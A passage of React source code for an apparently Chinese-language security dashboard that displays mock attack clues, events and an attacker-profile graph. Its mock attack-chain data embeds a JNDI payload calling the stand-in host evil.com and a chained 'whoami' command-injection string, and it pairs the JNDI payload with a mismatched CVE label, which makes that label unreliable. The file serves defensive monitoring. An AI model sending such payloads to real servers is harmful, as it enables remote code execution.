import React, { useState, useCallback, useMemo } from 'react';
import { Card, Table, Typography, Button, Tag, Drawer, Tabs, Modal, Timeline } from 'antd';
import type { ColumnsType } from 'antd/es/table';
import dayjs from 'dayjs';
import { ReactFlow, Node, Edge, Controls, Background, Handle, Position, MarkerType } from '@xyflow/react';
import '@xyflow/react/dist/style.css';
import { PlusOutlined, MinusOutlined } from '@ant-design/icons';
import { RiAedFill } from '@remixicon/react';

// 攻击者画像样式
const attackPortraitStyles = `
  .attack-portrait-flow .react-flow__attribution {
    display: none !important;
  }

  .attack-portrait-node:hover .react-flow__handle {
    opacity: 1 !important;
  }

  .attack-portrait-flow .react-flow__edge-path {
    stroke-width: 1;
  }

  .attack-portrait-flow .react-flow__arrowhead {
    fill: #b1b1b7;
    stroke: #b1b1b7;
  }
`;

// 攻击者画像节点组件
const AttackPortraitNode: React.FC<{ data: any }> = ({ data }) => {
    const isLargeNode = data.isLarge;
    const isChild = data.isChild;
    const isSubChild = data.isSubChild;
    const isActivityNode = data.isActivityNode;

    let nodeWidth = '200px';
    if (isActivityNode) {
        nodeWidth = '960px';
    } else if (isLargeNode) {
        nodeWidth = '600px';
    } else if (isSubChild) {
        nodeWidth = '300px';
    } else if (isChild) {
        nodeWidth = '140px';
    }

    return (
        <div
            className="attack-portrait-node"
            style={{
                padding: isActivityNode ? '20px 0' : (isChild ? '10px 15px' : '20px'),
                border: '1px solid #d9d9d9',
                borderRadius: '4px',
                backgroundColor: '#fff',
                width: nodeWidth,
                minWidth: nodeWidth,
                textAlign: 'center',
                boxSizing: 'border-box',
            }}
        >
            <Handle
                type="target"
                position={Position.Top}
                style={{
                    background: '#555',
                    width: 8,
                    height: 8,
                    opacity: 0,
                    transition: 'opacity 0.2s',
                    left: '50%',
                    transform: 'translateX(-50%)'
                }}
            />
            <Handle
                type="source"
                position={Position.Bottom}
                style={{
                    background: '#555',
                    width: 8,
                    height: 8,
                    opacity: 0,
                    transition: 'opacity 0.2s',
                    left: '50%',
                    transform: 'translateX(-50%)'
                }}
            />
            {data.label as React.ReactNode}
        </div>
    );
};

interface AttackClueRecord {
    key: string;
    level: 'high' | 'medium' | 'low';
    lastAttackTime: string;
    clueName: string;
    tags: string[];
    attackIp: string;
    attackIpCount: number;
    targetIp: string;
    targetIpCount: number;
    attackCount: number;
}

interface AttackEventRecord {
    key: string;
    level: 'high' | 'medium' | 'low';
    lastAttackTime: string;
    eventName: string;
    tags: string[];
    attackIp: string;
    attackIpCount: number;
    targetIp: string;
    targetIpCount: number;
    attackCount: number;
}

interface DetailRecord {
    key: string;
    attackIp: string;
    targetIp: string;
    targetIpCount: number;
    lastAttackTime: string;
}

interface AttackedIpDetailRecord {
    key: string;
    targetIp: string;
    assetType: string;
    behaviorType: '单次攻击' | '持续攻击';
    attackTimes?: number;
    attackTime: string;
}

const tabList = [
    { key: 'clues', tab: '攻击线索' },
    { key: 'events', tab: '攻击事件' },
];

// 自定义可展开节点组件
const ExpandableNode = ({ data }: { data: any }) => {
    const isExpanded = data.isExpanded;
    const hasChildren = data.children && data.children.length > 0;

    return (
        <div
            style={{
                padding: '12px 16px',
                borderRadius: '6px',
                border: '1px solid #d9d9d9',
                background: data.bgColor || '#fff',
                color: '#000',
                minWidth: '120px',
                position: 'relative',
            }}
        >
            <Handle
                type="target"
                position={Position.Left}
                style={{ opacity: 0, pointerEvents: 'none' }}
            />
            <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: '8px' }}>
                <Typography.Text
                    strong={data.level === 0}
                    style={{ color: '#000', fontSize: data.level === 0 ? '14px' : '13px' }}
                >
                    {data.label}
                </Typography.Text>
                {hasChildren && (
                    <Button
                        type="text"
                        size="small"
                        icon={isExpanded ? <MinusOutlined /> : <PlusOutlined />}
                        onClick={data.onToggle}
                        style={{
                            padding: '0 4px',
                            height: '20px',
                            minWidth: '20px',
                            color: '#bfbfbf',
                        }}
                    />
                )}
            </div>
            <Handle
                type="source"
                position={Position.Right}
                style={{ opacity: 0, pointerEvents: 'none' }}
            />
        </div>
    );
};

const nodeTypes = {
    expandable: ExpandableNode,
    attackPortraitNode: AttackPortraitNode,
};

const AttackClues: React.FC = () => {
    const [drawerOpen, setDrawerOpen] = useState(false);
    const [selectedClue, setSelectedClue] = useState<AttackClueRecord | null>(null);
    const [activeTabKey, setActiveTabKey] = useState<string>('clues');
    const [expandedNodes, setExpandedNodes] = useState<Set<string>>(new Set(['clues-parent', 'events-parent']));
    const [attackDetailModalOpen, setAttackDetailModalOpen] = useState(false);
    const [selectedAttackedIp, setSelectedAttackedIp] = useState<AttackedIpDetailRecord | null>(null);

    // 攻击者画像状态
    const [portraitExpandedNodes, setPortraitExpandedNodes] = useState<Set<string>>(new Set());
    const [portraitExpandedSubNodes, setPortraitExpandedSubNodes] = useState<Set<string>>(new Set());

    // 模拟数据 - 按线索等级排序（高、中、低）
    const clueOptions = [
        // 高危线索 - 可直接造成严重危害
        { name: '命令注入', tags: ['RCE', '远程执行', '系统命令'], level: 'high' as const },
        { name: 'SQL注入', tags: ['Web攻击', '数据库', '注入攻击'], level: 'high' as const },
        { name: '反序列化漏洞', tags: ['漏洞利用', 'Java', '远程执行'], level: 'high' as const },
        { name: '代码注入', tags: ['代码执行', '注入攻击', '动态执行'], level: 'high' as const },
        // 中危线索 - 可能造成一定危害
        { name: '跨站脚本攻击', tags: ['XSS', '前端安全', '脚本注入'], level: 'medium' as const },
        { name: '未授权访问', tags: ['权限绕过', '访问控制', '认证缺陷'], level: 'medium' as const },
        { name: '文件包含', tags: ['路径遍历', 'LFI', '文件读取'], level: 'medium' as const },
        { name: '应用程序暴力破解攻击', tags: ['密码爆破', '登录接口', '认证攻击'], level: 'medium' as const },
        // 低危线索 - 信息收集类
        { name: '扫描防护', tags: ['网络探测', '端口扫描', '信息收集'], level: 'low' as const },
        { name: '网络爬虫', tags: ['Web探测', '信息采集', '自动化抓取'], level: 'low' as const },
    ];

    const mockData: AttackClueRecord[] = clueOptions.map((clue, index) => ({
        key: String(index + 1),
        level: clue.level,
        lastAttackTime: dayjs().subtract(index * 2, 'hour').format('YYYY-MM-DD HH:mm:ss'),
        clueName: clue.name,
        tags: clue.tags,
        attackIp: `${45 + index}.${128 + index}.${10 + index}.${50 + index}`,
        attackIpCount: 5,
        targetIp: `192.168.1.${100 + index}`,
        targetIpCount: 3,
        attackCount: Math.floor(Math.random() * 500) + 1,
    }));

    // 攻击事件模拟数据 - 按事件等级排序（高、中、低）
    const eventOptions = [
        // 高危事件 - 已造成严重影响
        { name: 'WebShell攻击', tags: ['后门程序', 'Web服务器', '持久化控制'], level: 'high' as const },
        { name: '主机失陷', tags: ['完全控制', '系统沦陷', '远程操控'], level: 'high' as const },
        { name: '木马蠕虫攻击', tags: ['恶意软件', '自动传播', '系统感染'], level: 'high' as const },
        { name: '后门攻击', tags: ['持久化', '远程控制', '隐蔽通道'], level: 'high' as const },
        // 中危事件 - 存在潜在威胁
        { name: '主机权限提升', tags: ['本地提权', '漏洞利用', '系统权限'], level: 'medium' as const },
        { name: '隐蔽隧道', tags: ['流量隐藏', '协议封装', '绕过检测'], level: 'medium' as const },
        { name: '敏感信息泄露', tags: ['数据泄露', '配置暴露', '凭证泄露'], level: 'medium' as const },
        { name: '挖矿行为', tags: ['加密货币', '资源占用', '恶意挖矿'], level: 'medium' as const },
        // 低危事件 - 需关注但影响较小
        { name: '异常连接', tags: ['可疑外联', '异常流量', '连接行为'], level: 'low' as const },
        { name: '黑客工具特征', tags: ['渗透工具', '攻击框架', '扫描器'], level: 'low' as const },
    ];

    const mockEventData: AttackEventRecord[] = eventOptions.map((event, index) => ({
        key: String(index + 1),
        level: event.level,
        lastAttackTime: dayjs().subtract(index * 2, 'hour').format('YYYY-MM-DD HH:mm:ss'),
        eventName: event.name,
        tags: event.tags,
        attackIp: `${103 + index}.${56 + index}.${200 + index}.${30 + index}`,
        attackIpCount: 5,
        targetIp: `10.0.1.${50 + index}`,
        targetIpCount: 3,
        attackCount: Math.floor(Math.random() * 500) + 1,
    }));

    // 抽屉详情数据 - 基于选中的记录动态生成
    const getDetailData = (record: AttackClueRecord | AttackEventRecord | null): DetailRecord[] => {
        if (!record) return [];
        const baseAttackIp = record.attackIp;
        const baseTargetIp = record.targetIp;
        // 从基础IP生成相近的IP
        const attackIpParts = baseAttackIp.split('.').map(Number);
        const targetIpParts = baseTargetIp.split('.').map(Number);

        return Array.from({ length: 5 }, (_, index) => ({
            key: String(index + 1),
            attackIp: index === 0 ? baseAttackIp : `${attackIpParts[0]}.${attackIpParts[1]}.${attackIpParts[2]}.${attackIpParts[3] + index}`,
            targetIp: index === 0 ? baseTargetIp : `${targetIpParts[0]}.${targetIpParts[1]}.${targetIpParts[2]}.${targetIpParts[3] + index}`,
            targetIpCount: Math.floor(Math.random() * 5) + 1,
            lastAttackTime: dayjs().subtract(index * 3, 'hour').format('YYYY-MM-DD HH:mm:ss'),
        }));
    };

    // 被攻击IP详情数据 - 基于选中的记录动态生成
    const getAttackedIpData = (record: AttackClueRecord | AttackEventRecord | null): AttackedIpDetailRecord[] => {
        if (!record) return [];
        const baseTargetIp = record.targetIp;
        const targetIpParts = baseTargetIp.split('.').map(Number);

        const behaviorData: Array<{ behaviorType: '单次攻击' | '持续攻击'; attackTimes?: number }> = [
            { behaviorType: '持续攻击', attackTimes: 3 },
            { behaviorType: '单次攻击' },
            { behaviorType: '单次攻击' },
        ];

        return Array.from({ length: 3 }, (_, index) => ({
            key: String(index + 1),
            targetIp: index === 0 ? baseTargetIp : `${targetIpParts[0]}.${targetIpParts[1]}.${targetIpParts[2]}.${targetIpParts[3] + index}`,
            assetType: ['Web应用', '数据库服务器', '核心业务服务器'][index % 3],
            behaviorType: behaviorData[index].behaviorType,
            attackTimes: behaviorData[index].attackTimes,
            attackTime: dayjs().subtract(index * 4, 'hour').format('YYYY-MM-DD HH:mm:ss'),
        }));
    };

    const mockDetailData = getDetailData(selectedClue);
    const mockAttackedIpData = getAttackedIpData(selectedClue);

    const handleDetailClick = (record: AttackClueRecord | AttackEventRecord) => {
        setSelectedClue(record as AttackClueRecord);
        setDrawerOpen(true);
    };

    // 攻击者画像mock数据
    const attackPortraitMockData = useMemo(() => ({
        target: [
            { id: 'target-2', name: '北***局', count: 23 },
            { id: 'target-1', name: '中***院', count: 15 },
            { id: 'target-3', name: '航***院', count: 8 }
        ],
        method: [
            {
                id: 'method-1',
                name: 'SQL注入',
                count: 45,
                children: [
                    { id: 'method-1-1', name: 'Wordpress 2.2 SQL注入攻击尝试- xmlrpc.php 联合查询', count: 12 },
                    { id: 'method-1-2', name: 'MySQL盲注攻击', count: 8 },
                    { id: 'method-1-3', name: 'Oracle注入尝试', count: 4 }
                ]
            },
            { id: 'method-2', name: 'XSS攻击', count: 32 },
            { id: 'method-3', name: '暴力破解', count: 28 }
        ],
        industry: [
            { id: 'industry-1', name: '互联网', count: 56 },
            { id: 'industry-2', name: '制造业', count: 34 },
            { id: 'industry-3', name: '医疗卫生', count: 21 }
        ],
        port: [
            { id: 'port-1', name: '80', count: 78 },
            { id: 'port-2', name: '443', count: 65 },
            { id: 'port-3', name: '22', count: 43 }
        ]
    }), []);

    // 处理攻击画像节点点击
    const handlePortraitNodeClick = (nodeId: string) => {
        setPortraitExpandedNodes((prev) => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    };

    // 处理攻击画像子节点点击
    const handlePortraitSubNodeClick = (nodeId: string) => {
        setPortraitExpandedSubNodes((prev) => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    };

    // 动态生成攻击画像的nodes和edges
    const getAttackPortraitData = useCallback((customIp?: string) => {
        const nodes: any[] = [];
        const edges: any[] = [];

        const MAIN_NODE_WIDTH = 200;
        const CHILD_NODE_WIDTH = 140;
        const SUBCHILD_NODE_WIDTH = 300;
        const CHILD_NODE_SPACING = 20;
        const SUBCHILD_NODE_SPACING = 20;
        const GROUP_SPACING = 40;
        const IP_Y = 50;
        const ACTIVITY_Y = 250;
        const MAIN_Y = 520;
        const CHILD_Y = 670;
        const SUBCHILD_Y = 820;
        const EDGE_COLOR = '#b1b1b7';

        // 获取当前选中记录的攻击IP
        const currentAttackIp = customIp || selectedClue?.attackIp || '未知IP';

        // 四个主节点配置
        const mainNodesConfig = [
            {
                id: 'target',
                icon: '/images/mubiao.png',
                bgColor: '#E0F4FB',
                borderColor: '#0D75D6',
                color: '#333333',
                label: '攻击目标TOP10',
                data: attackPortraitMockData.target
            },
            {
                id: 'method',
                icon: '/images/shoufa.png',
                bgColor: '#DFF6E6',
                borderColor: '#2DA172',
                color: '#333333',
                label: '攻击手法TOP10',
                data: attackPortraitMockData.method
            },
            {
                id: 'industry',
                icon: '/images/hangye.png',
                bgColor: '#FBF0DE',
                borderColor: '#F08422',
                color: '#333333',
                label: '攻击行业TOP10',
                data: attackPortraitMockData.industry
            },
            {
                id: 'port',
                icon: '/images/duankou.png',
                bgColor: '#FCDEDC',
                borderColor: '#C54041',
                color: '#333333',
                label: '攻击端口TOP10',
                data: attackPortraitMockData.port
            }
        ];

        // 计算每个组的宽度和位置
        const groupInfos = mainNodesConfig.map(config => {
            const isExpanded = portraitExpandedNodes.has(config.id);
            const childCount = config.data.length;

            let groupWidth;
            if (isExpanded && childCount > 0) {
                groupWidth = childCount * CHILD_NODE_WIDTH + (childCount - 1) * CHILD_NODE_SPACING;
            } else {
                groupWidth = MAIN_NODE_WIDTH;
            }

            return {
                config,
                groupWidth,
                isExpanded,
                childCount
            };
        });

        // 计算所有组的总宽度
        const totalWidth = groupInfos.reduce((sum, info, index) => {
            return sum + info.groupWidth + (index < groupInfos.length - 1 ? GROUP_SPACING : 0);
        }, 0);

        // 计算起始 X 位置（整体居中）
        const startX = -totalWidth / 2;

        // IP节点（居中）
        nodes.push({
            id: 'ip',
            type: 'attackPortraitNode',
            position: { x: -300, y: IP_Y },
            data: {
                isLarge: true,
                label: (
                    <div>
                        <div style={{ fontSize: '24px', fontWeight: 'bold', marginBottom: '10px', textAlign: 'left', display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <img src="/images/huaxiang.png" alt="" style={{ width: '24px', height: '24px' }} />
                            <span>{currentAttackIp}</span>
                        </div>
                        <div style={{ display: 'flex', gap: '20px', color: '#999' }}>
                            <div style={{ flex: 1 }}>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>首次攻击时间：2025-01-23</div>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>最近攻击时间：2026-01-03</div>
                                <div style={{ fontSize: '12px', textAlign: 'left' }}>关联APT组织：海莲花</div>
                            </div>
                            <div style={{ flex: 1 }}>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>资产类型：云计算基础设施</div>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>地理位置：中国 福建 福州</div>
                                <div style={{ fontSize: '12px', textAlign: 'left' }}>运营商：阿里云</div>
                            </div>
                        </div>
                    </div>
                )
            }
        });

        // 活跃状态节点（折线图）
        const activityData = [
            { month: '2024-01', value: 120 },
            { month: '2024-02', value: 200 },
            { month: '2024-03', value: 150 },
            { month: '2024-04', value: 280 },
            { month: '2024-05', value: 210 },
            { month: '2024-06', value: 340 },
            { month: '2024-07', value: 260 },
            { month: '2024-08', value: 380 },
            { month: '2024-09', value: 290 },
            { month: '2024-10', value: 420 },
            { month: '2024-11', value: 350 },
            { month: '2024-12', value: 460 },
            { month: '2025-01', value: 380 },
            { month: '2025-02', value: 520 },
            { month: '2025-03', value: 430 },
            { month: '2025-04', value: 560 },
            { month: '2025-05', value: 490 },
            { month: '2025-06', value: 610 },
            { month: '2025-07', value: 540 },
            { month: '2025-08', value: 680 },
            { month: '2025-09', value: 590 },
            { month: '2025-10', value: 720 },
            { month: '2025-11', value: 650 },
            { month: '2025-12', value: 780 }
        ];
        const maxValue = Math.max(...activityData.map(d => d.value));
        const chartWidth = 900;
        const chartHeight = 80;
        const padding = 10;

        nodes.push({
            id: 'activity',
            type: 'attackPortraitNode',
            position: { x: -480, y: ACTIVITY_Y },
            data: {
                isLarge: true,
                isActivityNode: true,
                label: (
                    <div style={{ width: '100%', padding: '0 20px' }}>
                        <div style={{ fontSize: '14px', fontWeight: 600, marginBottom: '12px', textAlign: 'center', color: '#333' }}>
                            活跃状态：持续活跃期
                        </div>
                        <svg width={chartWidth} height={chartHeight} style={{ overflow: 'visible' }}>
                            <defs>
                                <linearGradient id="areaGradient" x1="0" y1="0" x2="0" y2="1">
                                    <stop offset="0%" stopColor="#1890ff" stopOpacity="0.4" />
                                    <stop offset="100%" stopColor="#1890ff" stopOpacity="0.05" />
                                </linearGradient>
                            </defs>

                            <line x1={padding} y1={0} x2={padding} y2={chartHeight - 20} stroke="#e0e0e0" strokeWidth="1" />
                            <line x1={padding} y1={chartHeight - 20} x2={chartWidth - padding} y2={chartHeight - 20} stroke="#e0e0e0" strokeWidth="1" />

                            <path
                                d={`
                                    M ${padding},${chartHeight - 20}
                                    ${activityData.map((d, i) => {
                                    const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                    const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                    return `L ${x},${y}`;
                                }).join(' ')}
                                    L ${chartWidth - padding},${chartHeight - 20}
                                    Z
                                `}
                                fill="url(#areaGradient)"
                            />

                            <polyline
                                points={activityData.map((d, i) => {
                                    const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                    const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                    return `${x},${y}`;
                                }).join(' ')}
                                fill="none"
                                stroke="#1890ff"
                                strokeWidth="2"
                            />

                            {activityData.map((d, i) => {
                                const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                const showLabel = i % 3 === 0 || i === activityData.length - 1;
                                return (
                                    <g key={i}>
                                        <circle cx={x} cy={y} r="2.5" fill="#1890ff" stroke="#fff" strokeWidth="1.5" />
                                        {showLabel && (
                                            <text x={x} y={chartHeight - 5} fontSize="9" textAnchor="middle" fill="#999">
                                                {d.month}
                                            </text>
                                        )}
                                    </g>
                                );
                            })}
                        </svg>
                    </div>
                )
            }
        });

        // IP到活跃状态节点的连接线
        edges.push({
            id: 'e-ip-activity',
            source: 'ip',
            target: 'activity',
            type: 'smoothstep',
            animated: true,
            style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
            markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
        });

        // 添加主节点和子节点
        let currentX = startX;
        groupInfos.forEach(({ config, groupWidth, isExpanded, childCount }) => {
            const mainNodeX = currentX + groupWidth / 2 - MAIN_NODE_WIDTH / 2;

            nodes.push({
                id: config.id,
                type: 'attackPortraitNode',
                position: { x: mainNodeX, y: MAIN_Y },
                data: {
                    isLarge: false,
                    label: (
                        <div style={{ fontSize: '14px', display: 'flex', alignItems: 'center', gap: '8px', justifyContent: 'center', cursor: 'pointer', whiteSpace: 'nowrap' }}>
                            <div style={{
                                width: '32px',
                                height: '32px',
                                borderRadius: '50%',
                                backgroundColor: config.bgColor,
                                display: 'flex',
                                alignItems: 'center',
                                justifyContent: 'center',
                                flexShrink: 0
                            }}>
                                <img src={config.icon} alt="" style={{ width: '18px', height: '18px' }} />
                            </div>
                            <span style={{ color: config.color, fontWeight: 600 }}>{config.label}</span>
                            <span style={{ fontSize: '12px', color: '#999' }}>
                                {isExpanded ? '▲' : '▼'}
                            </span>
                        </div>
                    )
                }
            });

            edges.push({
                id: `e-activity-${config.id}`,
                source: 'activity',
                target: config.id,
                type: 'smoothstep',
                animated: true,
                style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
            });

            if (isExpanded && childCount > 0) {
                const childrenTotalWidth = childCount * CHILD_NODE_WIDTH + (childCount - 1) * CHILD_NODE_SPACING;
                const mainNodeCenterX = mainNodeX + MAIN_NODE_WIDTH / 2;
                const childrenStartX = mainNodeCenterX - childrenTotalWidth / 2;

                config.data.forEach((item: any, index: number) => {
                    const childId = item.id;
                    const childX = childrenStartX + index * (CHILD_NODE_WIDTH + CHILD_NODE_SPACING);
                    const hasChildren = item.children && item.children.length > 0;
                    const isSubExpanded = portraitExpandedSubNodes.has(childId);

                    nodes.push({
                        id: childId,
                        type: 'attackPortraitNode',
                        position: { x: childX, y: CHILD_Y },
                        data: {
                            isLarge: false,
                            isChild: true,
                            label: (
                                <div style={{
                                    fontSize: '12px',
                                    textAlign: 'center',
                                    cursor: hasChildren ? 'pointer' : 'default',
                                    width: '100%',
                                    display: 'flex',
                                    flexDirection: 'column',
                                    alignItems: 'center',
                                    gap: '2px'
                                }}>
                                    <div style={{
                                        display: 'flex',
                                        alignItems: 'center',
                                        justifyContent: 'center',
                                        gap: '4px',
                                        whiteSpace: 'nowrap'
                                    }}>
                                        <span style={{ fontWeight: 600 }}>{item.name}</span>
                                        {hasChildren && (
                                            <span style={{ fontSize: '10px', color: '#999' }}>
                                                {isSubExpanded ? '▲' : '▼'}
                                            </span>
                                        )}
                                    </div>
                                    <div style={{ color: '#999', whiteSpace: 'nowrap', fontSize: '12px' }}>
                                        ({item.count}次)
                                    </div>
                                </div>
                            )
                        }
                    });

                    edges.push({
                        id: `e-${config.id}-${childId}`,
                        source: config.id,
                        target: childId,
                        type: 'smoothstep',
                        animated: true,
                        style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                        markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
                    });

                    if (hasChildren && isSubExpanded) {
                        const subChildren = item.children;
                        const subChildCount = subChildren.length;
                        const subChildrenTotalWidth = subChildCount * SUBCHILD_NODE_WIDTH + (subChildCount - 1) * SUBCHILD_NODE_SPACING;
                        const childCenterX = childX + CHILD_NODE_WIDTH / 2;
                        const subChildrenStartX = childCenterX - subChildrenTotalWidth / 2;

                        subChildren.forEach((subItem: any, subIndex: number) => {
                            const subChildId = subItem.id;
                            const subChildX = subChildrenStartX + subIndex * (SUBCHILD_NODE_WIDTH + SUBCHILD_NODE_SPACING);

                            nodes.push({
                                id: subChildId,
                                type: 'attackPortraitNode',
                                position: { x: subChildX, y: SUBCHILD_Y },
                                data: {
                                    isLarge: false,
                                    isChild: false,
                                    isSubChild: true,
                                    label: (
                                        <div style={{
                                            fontSize: '11px',
                                            textAlign: 'center',
                                            padding: '0 4px',
                                            lineHeight: '1.6',
                                            width: '100%',
                                            overflow: 'hidden'
                                        }}>
                                            <div style={{
                                                fontWeight: 600,
                                                marginBottom: '4px',
                                                whiteSpace: 'nowrap',
                                                overflow: 'hidden',
                                                textOverflow: 'ellipsis',
                                                width: '100%'
                                            }} title={subItem.name}>
                                                {subItem.name}
                                            </div>
                                            <div style={{ color: '#999', whiteSpace: 'nowrap' }}>({subItem.count}次)</div>
                                        </div>
                                    )
                                }
                            });

                            edges.push({
                                id: `e-${childId}-${subChildId}`,
                                source: childId,
                                target: subChildId,
                                type: 'smoothstep',
                                animated: true,
                                style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                                markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
                            });
                        });
                    }
                });
            }

            currentX += groupWidth + GROUP_SPACING;
        });

        return { attackNodes: nodes, attackEdges: edges };
    }, [portraitExpandedNodes, portraitExpandedSubNodes, attackPortraitMockData, selectedClue]);

    // 切换节点展开/折叠状态
    const toggleNode = useCallback((nodeId: string) => {
        setExpandedNodes(prev => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    }, []);

    // 生成 ReactFlow 节点和边
    const getFlowData = useCallback((customIp?: string) => {
        const nodes: Node[] = [];
        const edges: Edge[] = [];

        // 第二层：攻击线索和攻击事件
        const cluesData = [
            { name: '命令注入', count: 1 },
            { name: 'SQL注入', count: 1 },
            { name: '反序列化漏洞', count: 1 },
        ];

        const eventsData = [
            { name: 'WebShell攻击', count: 8 },
            { name: '主机失陷', count: 5 },
        ];

        const nodeSpacing = 70;

        // 计算攻击线索子节点的Y坐标和中点
        const cluesStartY = 20;
        const cluesChildrenYs = cluesData.map((_, index) => cluesStartY + index * nodeSpacing);
        const cluesParentY = (cluesChildrenYs[0] + cluesChildrenYs[cluesChildrenYs.length - 1]) / 2;

        // 计算攻击事件子节点的Y坐标和中点
        const eventsStartY = 260;
        const eventsChildrenYs = eventsData.map((_, index) => eventsStartY + index * nodeSpacing);
        const eventsParentY = (eventsChildrenYs[0] + eventsChildrenYs[eventsChildrenYs.length - 1]) / 2;

        // 计算攻击IP的Y坐标（攻击线索和攻击事件的中点）
        const attackIpY = (cluesParentY + eventsParentY) / 2;

        // 第一层：攻击IP节点
        const attackIp = customIp || selectedClue?.attackIp || '未知IP';
        nodes.push({
            id: 'attack-ip',
            type: 'expandable',
            position: { x: 50, y: attackIpY },
            data: {
                label: attackIp,
                level: 0,
                isExpanded: false,
                children: [],
            },
        });

        // 攻击线索节点（父节点居中于子节点）
        nodes.push({
            id: 'clues-parent',
            type: 'expandable',
            position: { x: 300, y: cluesParentY },
            data: {
                label: `攻击线索 (${cluesData.length})`,
                level: 1,
                isExpanded: expandedNodes.has('clues-parent'),
                children: cluesData,
                onToggle: () => toggleNode('clues-parent'),
            },
        });

        edges.push({
            id: 'e-attack-clues',
            source: 'attack-ip',
            target: 'clues-parent',
            animated: true,
        });

        // 如果攻击线索展开，显示子节点
        if (expandedNodes.has('clues-parent')) {
            cluesData.forEach((clue, index) => {
                const nodeId = `clue-${index}`;
                // 特殊处理"命令注入" (index === 0)
                const hasChildren = index === 0;

                nodes.push({
                    id: nodeId,
                    type: 'expandable',
                    position: { x: 600, y: cluesChildrenYs[index] },
                    data: {
                        label: `${clue.name} (${clue.count})`,
                        level: 2,
                        isExpanded: expandedNodes.has(nodeId),
                        children: hasChildren ? [{ id: 'child' }] : [],
                        onToggle: () => toggleNode(nodeId),
                    },
                });

                edges.push({
                    id: `e-clues-${index}`,
                    source: 'clues-parent',
                    target: nodeId,
                    animated: true,
                });

                // 扩展逻辑：命令注入 -> IP -> 漏洞 & Payload
                if (hasChildren && expandedNodes.has(nodeId)) {
                    // IP 节点
                    const ipNodeId = `${nodeId}-ip`;
                    nodes.push({
                        id: ipNodeId,
                        type: 'expandable',
                        position: { x: 900, y: cluesChildrenYs[index] },
                        data: {
                            label: '192.168.1.100（2）',
                            level: 3,
                            isExpanded: expandedNodes.has(ipNodeId),
                            children: [{ id: 'vuln-payload' }, { id: 'sibling-node' }], // 两个子节点
                            onToggle: () => toggleNode(ipNodeId),
                        },
                    });

                    edges.push({
                        id: `e-${nodeId}-ip`,
                        source: nodeId,
                        target: ipNodeId,
                        animated: true,
                    });

                    // 展开IP节点显示两个同级子节点
                    if (expandedNodes.has(ipNodeId)) {
                        // 1. 漏洞 & Payload 节点 (上移一点以避免重叠)
                        const infoNodeId = `${ipNodeId}-info`;
                        const payloadText = "cmd=${jndi:ldap://evil.com/exploit}";
                        const highlight = "${jndi:ldap://evil.com/exploit}";
                        const parts = payloadText.split(highlight);

                        const mergedLabel = (
                            <div style={{ textAlign: 'left', minWidth: '200px' }}>
                                <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                    命令注入: 漏洞利用CVE-2021-22005
                                </div>
                                <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                    <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                    {parts[0]}
                                    <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>{highlight}</span>
                                    {parts[1]}
                                </div>
                            </div>
                        );

                        nodes.push({
                            id: infoNodeId,
                            type: 'expandable',
                            position: { x: 1200, y: cluesChildrenYs[index] - 90 }, // Y轴向上偏移调整，使连线居中
                            data: {
                                label: mergedLabel,
                                level: 3,
                                isExpanded: false,
                                children: [],
                            },
                        });

                        edges.push({
                            id: `e-${ipNodeId}-info`,
                            source: ipNodeId,
                            target: infoNodeId,
                            type: 'smoothstep', // 使用 smoothstep 确保横平竖直
                            animated: true,
                        });

                        // 2. 新增的同级节点 (下移一点) - 异常行为
                        const siblingNodeId = `${ipNodeId}-sibling`;

                        const fileUploadLabel = (
                            <div style={{ textAlign: 'left', minWidth: '200px' }}>
                                <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                    命令注入: 请求中包含高危OS命令下载与网络请求特征,如:wget,ping,curl
                                </div>
                                <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                    <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                    command=test%20%26%26%20
                                    <span style={{ backgroundColor: '#fff556', color: '#000', padding: '0 2px' }}>whoami%26%26%20echo%20%22vulnerable%22</span>
                                </div>
                            </div>
                        );

                        nodes.push({
                            id: siblingNodeId,
                            type: 'expandable',
                            position: { x: 1200, y: cluesChildrenYs[index] + 30 }, // Y轴向下偏移调整，使连线居中
                            data: {
                                label: fileUploadLabel,
                                level: 3,
                                isExpanded: false,
                                children: [],
                            },
                        });
                        edges.push({
                            id: `e-${ipNodeId}-sibling`,
                            source: ipNodeId,
                            target: siblingNodeId,
